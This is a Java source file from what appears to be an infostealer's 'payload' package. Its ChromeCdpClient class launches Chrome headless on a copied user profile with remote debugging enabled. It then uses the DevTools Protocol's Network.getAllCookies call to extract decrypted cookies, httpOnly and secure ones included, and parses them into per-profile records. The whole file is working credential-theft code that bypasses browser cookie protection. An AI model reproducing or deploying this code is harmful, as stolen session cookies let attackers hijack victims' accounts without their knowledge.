package dev.jbootstrap.payload.browser;

import java.io.IOException;
import java.net.URI;
import java.nio.file.Path;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.net.http.WebSocket;
import java.nio.charset.StandardCharsets;
import java.time.Duration;
import java.util.ArrayList;
import java.util.List;
import java.util.concurrent.CompletableFuture;
import java.util.concurrent.CompletionStage;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicReference;

import dev.jbootstrap.payload.api.DevLog;

/**
 * Fetch decrypted cookies via Chrome DevTools Protocol (Network.getAllCookies).
 * Requires a real chrome.exe with a profile copy and --remote-debugging-port.
 */
final class ChromeCdpClient {

    private static final String LOG = "chrome-cdp";

    record Cookie(
            String domain,
            String name,
            String value,
            String path,
            long expires,
            boolean secure,
            boolean httpOnly,
            String sameSite,
            String profile,
            String browser) {
        Cookie(String domain, String name, String value, String path,
                long expires, boolean secure, boolean httpOnly) {
            this(domain, name, value, path, expires, secure, httpOnly, "", "", "");
        }

        Cookie(String domain, String name, String value, String path,
                long expires, boolean secure, boolean httpOnly, String profile) {
            this(domain, name, value, path, expires, secure, httpOnly, "", profile, "");
        }

        Cookie(String domain, String name, String value, String path,
                long expires, boolean secure, boolean httpOnly, String profile, String browser) {
            this(domain, name, value, path, expires, secure, httpOnly, "", profile, browser);
        }
    }

    private ChromeCdpClient() {}

    static List<Cookie> fetchCookies(Path chromeExe, Path userDataDir, int port, int timeoutSec)
            throws Exception {
        Process proc = startChrome(chromeExe, userDataDir, port);
        try {
            waitForDebugger(port, timeoutSec);
            String wsUrl = debuggerWsUrl(port);
            DevLog.info(LOG, "CDP ws=" + wsUrl);
            return getAllCookies(wsUrl, timeoutSec);
        } finally {
            proc.destroyForcibly();
            proc.waitFor(5, TimeUnit.SECONDS);
        }
    }

    private static Process startChrome(Path chromeExe, Path userDataDir, int port) throws IOException {
        ProcessBuilder pb = new ProcessBuilder(
                chromeExe.toAbsolutePath().toString(),
                "--user-data-dir=" + userDataDir.toAbsolutePath(),
                "--remote-debugging-port=" + port,
                "--headless=new",
                "--no-first-run",
                "--no-default-browser-check",
                "--disable-gpu",
                "--disable-sync",
                "--disable-background-networking",
                "about:blank");
        pb.redirectError(ProcessBuilder.Redirect.DISCARD);
        pb.redirectOutput(ProcessBuilder.Redirect.DISCARD);
        return pb.start();
    }

    private static void waitForDebugger(int port, int timeoutSec) throws Exception {
        HttpClient client = HttpClient.newBuilder()
                .connectTimeout(Duration.ofSeconds(5))
                .build();
        long deadline = System.nanoTime() + TimeUnit.SECONDS.toNanos(timeoutSec);
        while (System.nanoTime() < deadline) {
            try {
                HttpRequest req = HttpRequest.newBuilder()
                        .uri(URI.create("http://127.0.0.1:" + port + "/json/version"))
                        .timeout(Duration.ofSeconds(3))
                        .GET()
                        .build();
                HttpResponse<String> resp = client.send(req, HttpResponse.BodyHandlers.ofString());
                if (resp.statusCode() == 200 && resp.body().contains("webSocketDebuggerUrl")) {
                    return;
                }
            } catch (Exception ignored) {
                /* retry */
            }
            Thread.sleep(400);
        }
        throw new IllegalStateException("CDP debugger not ready on port " + port);
    }

    private static String debuggerWsUrl(int port) throws Exception {
        HttpClient client = HttpClient.newHttpClient();
        HttpRequest req = HttpRequest.newBuilder()
                .uri(URI.create("http://127.0.0.1:" + port + "/json/version"))
                .GET()
                .build();
        String body = client.send(req, HttpResponse.BodyHandlers.ofString()).body();
        String key = "\"webSocketDebuggerUrl\":\"";
        int i = body.indexOf(key);
        if (i < 0) {
            throw new IllegalStateException("no webSocketDebuggerUrl in /json/version");
        }
        i += key.length();
        int j = body.indexOf('"', i);
        return body.substring(i, j).replace("\\/", "/");
    }

    private static List<Cookie> getAllCookies(String wsUrl, int timeoutSec) throws Exception {
        AtomicReference<String> lastMsg = new AtomicReference<>("");
        CountDownLatch got = new CountDownLatch(1);
        HttpClient client = HttpClient.newHttpClient();

        WebSocket.Listener listener = new WebSocket.Listener() {
            @Override
            public void onOpen(WebSocket webSocket) {
                webSocket.request(1);
                webSocket.sendText("{\"id\":1,\"method\":\"Network.getAllCookies\"}", true);
            }

            @Override
            public CompletionStage<?> onText(WebSocket webSocket, CharSequence data, boolean last) {
                lastMsg.set(data.toString());
                if (data.toString().contains("\"id\":1") && data.toString().contains("\"cookies\"")) {
                    got.countDown();
                }
                webSocket.request(1);
                return CompletableFuture.completedFuture(null);
            }

            @Override
            public void onError(WebSocket webSocket, Throwable error) {
                DevLog.error(LOG, "ws error: " + error.getMessage());
                got.countDown();
            }
        };

        WebSocket ws = client.newWebSocketBuilder()
                .connectTimeout(Duration.ofSeconds(10))
                .buildAsync(URI.create(wsUrl), listener)
                .join();

        if (!got.await(timeoutSec, TimeUnit.SECONDS)) {
            ws.sendClose(WebSocket.NORMAL_CLOSURE, "timeout");
            throw new IllegalStateException("CDP timeout waiting for cookies");
        }
        ws.sendClose(WebSocket.NORMAL_CLOSURE, "done");

        return parseCookies(lastMsg.get());
    }

    private static List<Cookie> parseCookies(String json) {
        List<Cookie> out = new ArrayList<>();
        int cookiesIdx = json.indexOf("\"cookies\"");
        if (cookiesIdx < 0) {
            return out;
        }
        int arrStart = json.indexOf('[', cookiesIdx);
        if (arrStart < 0) {
            return out;
        }
        int arrEnd = findMatching(json, arrStart, '[', ']');
        if (arrEnd < 0) {
            return out;
        }
        String arr = json.substring(arrStart + 1, arrEnd);
        for (String obj : splitObjects(arr)) {
            if (obj.isBlank()) {
                continue;
            }
            String domain = fieldStr(obj, "domain");
            String name = fieldStr(obj, "name");
            String value = fieldStr(obj, "value");
            if (name == null || name.isBlank()) {
                continue;
            }
            String sameSite = fieldStr(obj, "sameSite");
            out.add(new Cookie(
                    domain == null ? "" : domain,
                    name,
                    value == null ? "" : value,
                    fieldStr(obj, "path"),
                    fieldLong(obj, "expires"),
                    fieldBool(obj, "secure"),
                    fieldBool(obj, "httpOnly"),
                    sameSite == null ? "" : sameSite,
                    "",
                    ""));
        }
        return out;
    }

    private static String fieldStr(String obj, String key) {
        String n = "\"" + key + "\":\"";
        int i = obj.indexOf(n);
        if (i < 0) {
            return "";
        }
        i += n.length();
        StringBuilder sb = new StringBuilder();
        while (i < obj.length()) {
            char c = obj.charAt(i++);
            if (c == '\\' && i < obj.length()) {
                sb.append(obj.charAt(i++));
                continue;
            }
            if (c == '"') {
                break;
            }
            sb.append(c);
        }
        return sb.toString();
    }

    private static long fieldLong(String obj, String key) {
        String n = "\"" + key + "\":";
        int i = obj.indexOf(n);
        if (i < 0) {
            return 0;
        }
        i += n.length();
        int j = i;
        while (j < obj.length() && "0123456789.-".indexOf(obj.charAt(j)) >= 0) {
            j++;
        }
        try {
            return (long) Double.parseDouble(obj.substring(i, j));
        } catch (Exception e) {
            return 0;
        }
    }

    private static boolean fieldBool(String obj, String key) {
        String n = "\"" + key + "\":";
        int i = obj.indexOf(n);
        if (i < 0) {
            return false;
        }
        return obj.regionMatches(i + n.length(), "true", 0, 4);
    }

    private static int findMatching(String s, int start, char open, char close) {
        int depth = 0;
        for (int i = start; i < s.length(); i++) {
            char c = s.charAt(i);
            if (c == open) {
                depth++;
            } else if (c == close) {
                depth--;
                if (depth == 0) {
                    return i;
                }
            }
        }
        return -1;
    }

    private static List<String> splitObjects(String arrayBody) {
        List<String> out = new ArrayList<>();
        int depth = 0;
        int start = -1;
        for (int i = 0; i < arrayBody.length(); i++) {
            char c = arrayBody.charAt(i);
            if (c == '{') {
                if (depth == 0) {
                    start = i;
                }
                depth++;
            } else if (c == '}') {
                depth--;
                if (depth == 0 && start >= 0) {
                    out.add(arrayBody.substring(start, i + 1));
                    start = -1;
                }
            }
        }
        return out;
    }
}
